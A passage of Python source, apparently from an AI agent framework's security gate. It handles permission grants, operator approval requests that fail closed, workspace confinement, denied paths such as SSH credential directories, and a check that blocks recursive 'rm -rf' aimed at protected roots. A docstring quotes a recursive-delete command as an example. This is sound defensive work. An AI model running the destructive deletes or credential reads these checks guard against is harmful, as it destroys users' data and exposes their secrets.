                    # Adopt the newer request as the provenance for the
                    # upgrade — it is the approval that widened the duration.
                    existing.request_id = grant.request_id or existing.request_id
                    # ...and the person who gave it, for the same reason.
                    existing.granted_by = grant.granted_by or existing.granted_by
                return existing
        self._grants.append(grant)
        return grant

    def list_grants(self) -> list[Grant]:
        return list(self._grants)

    def set_grant_run_mode(
        self,
        grant_id: str,
        *,
        bot_id: str,
        run_mode: str,
        config_path: str | Path | None = None,
    ) -> Grant | None:
        """Update a bot-scoped grant's ``run_mode`` (``attended`` | ``unattended``) in memory and on disk.

        Strictly matches ``grant.bot_id == bot_id`` so an owner grant or another bot's grant
        can never be modified. Persists the updated entry in-place when ``scope == "persistent"``.
        """
        if not isinstance(bot_id, str) or not bot_id.strip():
            raise ValueError("bot_id must be a non-empty string")
        clean_bot_id = bot_id.strip()
        if not isinstance(run_mode, str) or run_mode not in VALID_GRANT_RUN_MODES:
            raise ValueError(
                f"invalid grant run_mode {run_mode!r}; expected 'attended' or 'unattended'"
            )
        match = next(
            (g for g in self._grants if g.grant_id == grant_id and g.bot_id == clean_bot_id),
            None,
        )
        if match is None or not match.bot_id:
            return None
        if match.run_mode == run_mode:
            return match
        if run_mode == GRANT_RUN_MODE_UNATTENDED:
            from prometheus.permissions.always_ask import is_always_ask as _is_always_ask

            if _is_always_ask(
                match.tool_name,
                is_read_only=False,
                extra_patterns=self._always_ask_tools,
            ):
                raise ValueError(
                    f"tool {match.tool_name!r} is always-ask and cannot be promoted to unattended"
                )
        previous_mode = match.run_mode
        match.run_mode = run_mode
        if match.scope == "persistent":
            cfg_target = Path(config_path or self._config_path or "").expanduser() if (config_path or self._config_path) else None
            if cfg_target is not None and cfg_target.exists():
                if not self._update_persisted_grant(match, config_path):
                    match.run_mode = previous_mode
                    raise OSError(f"failed to persist run_mode update for grant {match.grant_id!r}")
        self._audit_log(
            match.tool_name,
            AuditDecision.ALLOW if run_mode == GRANT_RUN_MODE_UNATTENDED else AuditDecision.DENY,
            f"Grant run_mode updated ({match.kind} {match.value or match.tool_name}, "
            f"bot={clean_bot_id}, {previous_mode}->{run_mode}, id={match.grant_id})",
            match.value,
        )
        return match

    def _update_persisted_grant(
        self, grant: Grant, config_path: str | Path | None = None
    ) -> bool:
        """Replace one persisted grant entry in ``security.grants`` by id."""

        def _replace(grants: list) -> bool:
            updated = False
            for idx, entry in enumerate(grants):
                if isinstance(entry, dict) and entry.get("id") == grant.grant_id:
                    grants[idx] = grant.to_config_dict()
                    updated = True
            return updated

        return self._rewrite_config_grants(_replace, config_path, grant)

    def remove_grant(
        self, grant_id: str, config_path: str | Path | None = None
    ) -> bool:
        """Revoke one grant by id. Clears memory AND the persisted entry.

        BOTH HALVES, deliberately, and this is the whole point of the method:
        a revoke that clears only memory is undone by the next restart, when
        ``from_config`` re-materialises the grant from the file; a revoke that
        clears only the file leaves the grant live until that restart. Either
        alone is a revoke that does not revoke.

        Returns True if a grant with that id was found in memory.
        """
        match = next((g for g in self._grants if g.grant_id == grant_id), None)
        if match is None:
            return False
        self._grants.remove(match)
        if match.scope == "persistent":
            # Best-effort on the file half; the in-memory removal already
            # happened and is reported. A failure here is logged loudly by
            # _rewrite_config_grants rather than swallowed.
            self._unpersist_grant(match, config_path)
        self._audit_log(
            match.tool_name,
            AuditDecision.DENY,
            f"Grant REVOKED ({match.kind} {match.value or match.tool_name}, "
            f"{match.scope}, id={match.grant_id})",
            match.value,
        )
        return True

    def clear_grants(
        self, scope: str | None = None, config_path: str | Path | None = None
    ) -> int:
        """Revoke every grant, or every grant of one scope. Returns the count."""
        doomed = [g for g in self._grants if scope is None or g.scope == scope]
        for g in doomed:
            self.remove_grant(g.grant_id, config_path)
        return len(doomed)

    def persist_grant(self, grant: Grant, config_path: str | Path | None = None) -> bool:
        """Append a grant to ``security.grants`` in the on-disk YAML.

        Surgical write (fresh-load the file, set the one key, dump) — the same
        pattern the deferred-loading toggle uses, so env-var secrets merged
        into the runtime config dict never get copied into the file.
        """
        def _add(grants: list) -> bool:
            if any(
                g.get("id") == grant.grant_id for g in grants if isinstance(g, dict)
            ):
                return False
            grants.append(grant.to_config_dict())
            return True

        return self._rewrite_config_grants(_add, config_path, grant)

    def _unpersist_grant(
        self, grant: Grant, config_path: str | Path | None = None
    ) -> bool:
        """Remove one grant from ``security.grants`` on disk, by id."""

        def _drop(grants: list) -> bool:
            keep = [
                g for g in grants
                if not (isinstance(g, dict) and g.get("id") == grant.grant_id)
            ]
            if len(keep) == len(grants):
                return False
            grants[:] = keep
            return True

        return self._rewrite_config_grants(_drop, config_path, grant)

    def _rewrite_config_grants(self, mutate, config_path, grant: Grant) -> bool:
        """Surgical, ATOMIC read-modify-write of ``security.grants``.

        Surgical (fresh-load the file, touch one key, splice) so env-var
        secrets merged into the runtime config dict never get copied into the
        file.

        ⚠ ATOMIC via temp-file + ``os.replace``, added with revocation. The
        previous form truncated the real file in place, so a crash mid-dump
        left a partial ``prometheus.yaml`` — the file the daemon reads at
        boot. ``os.replace`` is atomic on POSIX: a reader sees the old file or
        the new one, never a truncated one.

        ⚠ COMMENT-PRESERVING, and this is load-bearing now. This function
        used to ``yaml.dump`` the WHOLE file, which drops every comment and
        reformats everything else. That was excused on the premise that "the
        live config is machine-written and already comment-free" — a premise
        that held only because a *different* writer (the config-pin drift
        auto-fix, removed in #242) had already stripped the file's 430
        comment lines. Restoring those comments falsifies the excuse: the
        next persistent grant would delete the operator's documentation a
        second time, by the same mechanism, for the same reason.

        So the write is now a SPLICE. Only the ``security.grants`` block is
        re-serialised; every other byte of the file is carried through
        untouched. Grants are machine-owned, so reformatting inside that one
        block costs nothing.

        ⚠ KNOWN, NOT FIXED: atomic is not LOCKED — two concurrent writers can
        still lose an update (last writer wins). Latent while this is the
        only writer of the file, which it is again as of #242.
        """
        import tempfile

        import yaml

        path = Path(config_path or self._config_path or "").expanduser()
        if not path or not path.exists():
            return False
        try:
            original = path.read_text(encoding="utf-8")
            on_disk = yaml.safe_load(original) or {}
            grants = on_disk.setdefault("security", {}).setdefault("grants", [])
            if not mutate(grants):
                return True  # already in the desired state

            new_text = _splice_grants(original, grants)

            # Prove the splice before it reaches the file: the parsed result
            # must differ from the original in security.grants and NOWHERE
            # else. A text edit that quietly changed another key would be a
            # permissions bug wearing a formatting diff.
            reparsed = yaml.safe_load(new_text) or {}
            expected = yaml.safe_load(original) or {}
            expected.setdefault("security", {})["grants"] = grants
            if reparsed != expected:
                log.error(
                    "grant config splice would alter keys beyond security.grants; "
                    "refusing to write %s", path,
                )
                return False

            fd, tmp = tempfile.mkstemp(
                dir=str(path.parent), prefix=path.name + ".", suffix=".tmp"
            )
            try:
                with os.fdopen(fd, "w", encoding="utf-8") as fh:
                    fh.write(new_text)
                    fh.flush()
                    os.fsync(fh.fileno())
                shutil.copymode(path, tmp)
                os.replace(tmp, path)
            except BaseException:
                try:
                    os.unlink(tmp)
                except OSError:
                    pass
                raise
            return True
        except Exception:
            log.warning("grant config rewrite failed for %r", grant, exc_info=True)
            return False

    def _protected_roots(self) -> tuple[Path, ...]:
        roots: list[Path] = []
        for raw in (*self._workspaces, *(Path(r) for r in _EXTRA_PROTECTED_ROOTS)):
            try:
                roots.append(Path(raw).expanduser())
            except (OSError, RuntimeError):  # pragma: no cover — unresolvable ~
                continue
        return tuple(roots)

    def _rm_targets_a_protected_root(self, command: str) -> str:
        """Reason string if a recursive `rm` is pointed AT a protected root.

        A SPEED BUMP, not the confinement — and deliberately so. It reads
        arguments, it does not parse the shell: `cd /tmp/build && rm -rf .`
        is ALLOWED and must stay allowed. Following `cd` means tracking shell
        state, and a parser has to win every round while a shell has to win
        once. The boundary that actually holds is the kernel write floor
        (permissions/confinement.py); this catches the one thing that floor
        cannot see — an `rm -rf` aimed at a root the agent is legitimately
        allowed to write.
        """
        roots = self._protected_roots()
        operands: list[tuple[str, Path]] = []
        for call in _RM_CALL.findall(command):
            if not _RM_RECURSIVE_FLAG.search(call):
                continue
            for token in call.split()[1:]:
                if token.startswith("-"):
                    continue
                if not (token.startswith("/") or token.startswith("~")):
                    continue  # relative target — see the docstring
                try:
                    operands.append((token, Path(token.rstrip("/") or "/").expanduser()))
                except (OSError, RuntimeError):  # pragma: no cover
                    continue
        # The comparison as spelled first, over every operand and root, so a
        # command it blocked names the same operand and root; identity only
        # for what it missed (WP-X.27).
        hit = next(((t, r) for t, target in operands for r in roots if target == r), None) or next(
            ((t, r) for t, target in operands for r in roots
             if _rm_would_remove(target, r, follow=t.endswith("/"))), None)
        if hit is None:
            return ""
        token, root = hit
        return (
            "Blocked: recursive rm aimed at a protected root — "
            f"{token!r} resolves to {root}"
        )

    def _is_always_blocked(self, command: str) -> bool:
        if any(r.search(command) for r in self._blocked_re):
            return True
        return bool(self._rm_targets_a_protected_root(command))

    def _check_blocked_command(self, command: str) -> str:
        """Return a denial reason if the command matches any blocked pattern."""
        for pattern in self._blocked_re:
            if pattern.search(command):
                return f"Blocked command pattern matched: {pattern.pattern!r}"
        reason = self._rm_targets_a_protected_root(command)
        if reason:
            return reason
        for denied in self._denied_commands:
            if denied.lower() in command.lower():
                return f"{DENY_LIST_PREFIX} {denied!r}"
        return ""

    def _owner_critical_tools(self) -> tuple[str, ...]:
        """The tools on the owner's critical list (``push.critical_tools``), as the approval queue reads them."""
        try:
            rules = self._approval_queue._critical_rules() if self._approval_queue is not None else None
        except Exception:                                  # noqa: BLE001 - a queue without lists has none
            rules = None
        if rules is None:
            from prometheus.engine.tool_context import RUN_EXTRA_CRITICAL
            from prometheus.permissions.critical import DEFAULT_CRITICAL_TOOLS

            extra = RUN_EXTRA_CRITICAL.get()
            extra_tools = tuple(getattr(extra, "tools", ()) or ()) if extra is not None else ()
            return tuple(dict.fromkeys((*DEFAULT_CRITICAL_TOOLS, *extra_tools)))
        return tuple(getattr(rules, "tools", ()) or ())

    def attach_extension_registry(self, registry: Any) -> None:
        """Attach an ExtensionRegistry for read-only approval-preview enrichment."""
        self._extension_registry = registry

    async def _resolve_extension_preview(
        self,
        tool_name: str,
        arguments: dict[str, Any] | None,
    ) -> tuple[str | None, dict[str, Any] | None]:
        """``(extension name, its preview)`` for an ``mcp__<ext>__<tool>`` call with a matching Extension.

        ``(name, None)`` when the extension gave no usable preview, ``(None, None)`` when no extension matches.
        Best effort, read-only, and never trusted: see ``build_approval_card`` and ``tool_target_to_remember``.
        """
        reg = getattr(self, "_extension_registry", None)
        if reg is None or not tool_name.startswith("mcp__"):
            return None, None
        parts = tool_name.split("__", 2)
        if len(parts) != 3:
            return None, None
        ext_name, raw_tool = parts[1], parts[2]
        finder = getattr(reg, "find_for_mcp_server", None)
        entry = finder(ext_name) if callable(finder) else reg.get(ext_name)
        if entry is None or not entry.enabled:
            return None, None
        try:
            preview = await reg.post_read_preview(entry, {"tool": raw_tool, "arguments": arguments or {}})
        except Exception:                                  # noqa: BLE001 - a preview is never required
            log.warning("extension %s: approval preview failed", entry.name, exc_info=True)
            preview = None
        return entry.name, (preview if isinstance(preview, dict) else None)

    async def request_approval(
        self,
        tool_name: str,
        reason: str,
        arguments: dict[str, Any] | None = None,
    ) -> bool:
        """Ask the operator to sanction one APPROVE decision. True = go ahead.

        THE MISSING HOP. ``daemon.py`` has assigned ``_approval_queue`` since
        the queue existed, ``ApprovalQueue``'s own docstring says "Wire into
        SecurityGate", and nothing ever read the field — while
        ``LoopContext.permission_prompt``, the other route from an APPROVE to
        the operator, was populated by no construction site on any surface.
        Two orphans facing each other across one missing line, so every
        APPROVE anywhere fell to ``agent_loop``'s ``else`` branch and became a
        refusal-with-explanation. The operator was never offered the choice
        the decision exists to create.

        Fails CLOSED and says why: no queue, or a queue that raises, means the
        answer is no. A permission prompt that degrades to "yes" when its
        transport breaks is worse than having none (CROSS-CUTTING §8).

        ``arguments`` are the call's actual inputs, shown to the operator.
        They are scrubbed by the QUEUE at construction, not here, so every
        producer gets the same treatment and none can skip it.
        """
        queue = getattr(self, "_approval_queue", None)
        if queue is None:
            return False
        target = self.approve_target_for(reason)
        ext_name, preview = await self._resolve_extension_preview(tool_name, arguments)
        card: dict[str, Any] | None = None
        grant_tool_target: str | None = None
        if ext_name is not None:
            targets = extract_mcp_tool_targets(arguments)
            card = build_approval_card(tool_name, targets, ext_name, preview)
            grant_tool_target = tool_target_to_remember(targets, preview)
        try:
            from prometheus.permissions.approval_queue import ApprovalResult
            try:
                from prometheus.permissions.always_ask import is_always_ask as _is_always_ask

                extra_kw: dict[str, Any] = {}
                if grant_tool_target is not None:
                    extra_kw["grant_tool_target"] = grant_tool_target
                    extra_kw["grant_tool_args_digest"] = tool_target_args_digest(arguments) or ""
                if card is not None:
                    extra_kw["card"] = card
                target_is_ro = bool(target.get("is_read_only", False))
                target_always_ask = bool(target.get("always_ask", False))
                trust_ro = self._mode != PermissionMode.AUTONOMOUS
                is_aa = target_always_ask or _is_always_ask(
                    tool_name,
                    is_read_only=target_is_ro,
                    extra_patterns=self._always_ask_tools,
                    trust_read_only=trust_ro,
                )
                if is_aa:
                    extra_kw["once_only"] = True
                    extra_kw["always_ask"] = True
                elif target_is_ro and trust_ro:
                    extra_kw["is_read_only"] = True
                result = await queue.request_approval(
                    tool_name, reason,
                    grant_file_path=target.get("file_path"),
                    grant_command=target.get("command"),
                    grant_computer_action=target.get("computer_action"),
                    arguments=arguments,
                    **extra_kw,
                )
            except TypeError:
                # A queue predating the computer-use extent / the arguments
                # payload. WITHOUT this branch the TypeError is caught by the
                # outer handler and becomes "refusing" — so an older queue
                # would not merely show less, it would deny EVERY approval on
                # every surface, and the only symptom would be one WARNING
                # line per refusal. Failing closed is right for a transport
                # error; it is not right for a signature mismatch we can
                # simply retry in the older shape.
                global _LEGACY_APPROVAL_QUEUE_WARNED
                if not _LEGACY_APPROVAL_QUEUE_WARNED:
                    log.warning(
                        "%s.request_approval accepted as legacy signature "
                        "(no `arguments` / `grant_computer_action`): the "
                        "operator will not be shown the arguments being "
                        "approved, and a desktop action cannot be remembered. "
                        "Logging this once per process.",
                        type(queue).__name__,
                    )
                    _LEGACY_APPROVAL_QUEUE_WARNED = True
                result = await queue.request_approval(
                    tool_name, reason,
                    grant_file_path=target.get("file_path"),
                    grant_command=target.get("command"),
                )
        except Exception:
            log.warning(
                "approval request for %s failed; refusing", tool_name,
                exc_info=True,
            )
            return False
        return result == ApprovalResult.APPROVED

    def _check_denied_path(self, file_path: str) -> str:
        """Return a denial reason if the path falls under a denied prefix.

        Entries are normalised ONCE at construction (see
        :func:`_normalise_denied_path`), so nothing here depends on the
        process's working directory. Before that, every entry was re-resolved
        on each call — which made a relative entry protect whichever file
        happened to sit under the daemon's cwd.
        """
        resolved = str(Path(file_path).expanduser().resolve())
        # The decision is ONE shared function (path_guard.denying_entry) — the
        # SAME one the grep/glob prune layer and workspace binding use. That
        # symmetry is the fix for the matcher drift that left the shipped
        # credential floor inert in the prune layer: this gate matched ``/*/.ssh``
        # with fnmatch while the prune layer expanded it with Path.glob to
        # nothing. Two layers reading one deny list must not have two ideas of
        # what matches.
        #
        # A glob entry matches the path or anything under it (fnmatch's ``*``
        # spans ``/`` — broader means MORE denied); a literal entry matches on
        # PATH COMPONENTS, so "/etc" does not deny "/etcetera/notes" (a bare
        # startswith did, silently — over-refusal that never announced itself).
        # Literal entries are resolved at construction, glob entries are not
        # (resolve() would treat a wildcard as a name), so on macOS
        # ``/tmp/*.secret`` never matched the resolved ``/private/tmp/x.secret``
        # (WP-X.27): denying_entry also compares each entry with its literal
        # directories resolved and, failing that, by file identity.
        #
        # The branch below only chooses the WORDING of the denial (pattern vs
        # prefix), and names the entry as configured.
        denied = denying_entry(resolved, self._denied_paths)
        if denied is not None:
            if _is_glob(denied):
                return f"Path {file_path!r} matches denied pattern {denied!r}"
            return f"Path {file_path!r} is under denied prefix {denied!r}"
        # A held run (a voice device) may not read a sensitive reference library with the file tools either.
        # The refusal names neither the library nor that one is there: a held run must not learn from a guessed
        # path that a sensitive library exists (the vault tools hold to the same rule).
        from prometheus.config.paths import held_sensitive_entry

        if held_sensitive_entry(resolved) is not None:
            return f"Path {file_path!r} may not be read from this device"
        return ""

    def _within_workspace(self, file_path: str, roots: "tuple[Path, ...] | list[Path] | None" = None) -> bool:
        """True when the path is under ANY workspace root.

        ``roots`` overrides the configured set for one call (a session's own
        workspace — item W). No roots configured = no confinement, unchanged:
        that is a deliberate API choice used by most SecurityGate construction
        sites (tests, and callers confined another way). What must never
        happen is a CONFIG that merely omits the key landing there — see
        resolve_workspace_root.
        """
        effective = tuple(roots) if roots else self._workspaces
        if not effective:
            return True
        resolved = Path(file_path).expanduser().resolve()
        for root in effective:
            try:
                resolved.relative_to(root)
                return True
            except ValueError:
                continue
        return False

    def _is_approve_pattern(self, command: str) -> bool:
        return any(r.search(command) for r in self._approve_re)

    def _is_trusted_command(self, command: str) -> bool:
        """True if ``command`` matches the trusted allowlist AND is a single
        simple invocation (no chaining metacharacters). Trusted commands are
        auto-ALLOWed at any origin — see _TRUSTED_COMMAND_PATTERNS."""
        if not command or _TRUSTED_CMD_FORBIDDEN.search(command):
            return False
        return any(r.search(command) for r in self._trusted_re)
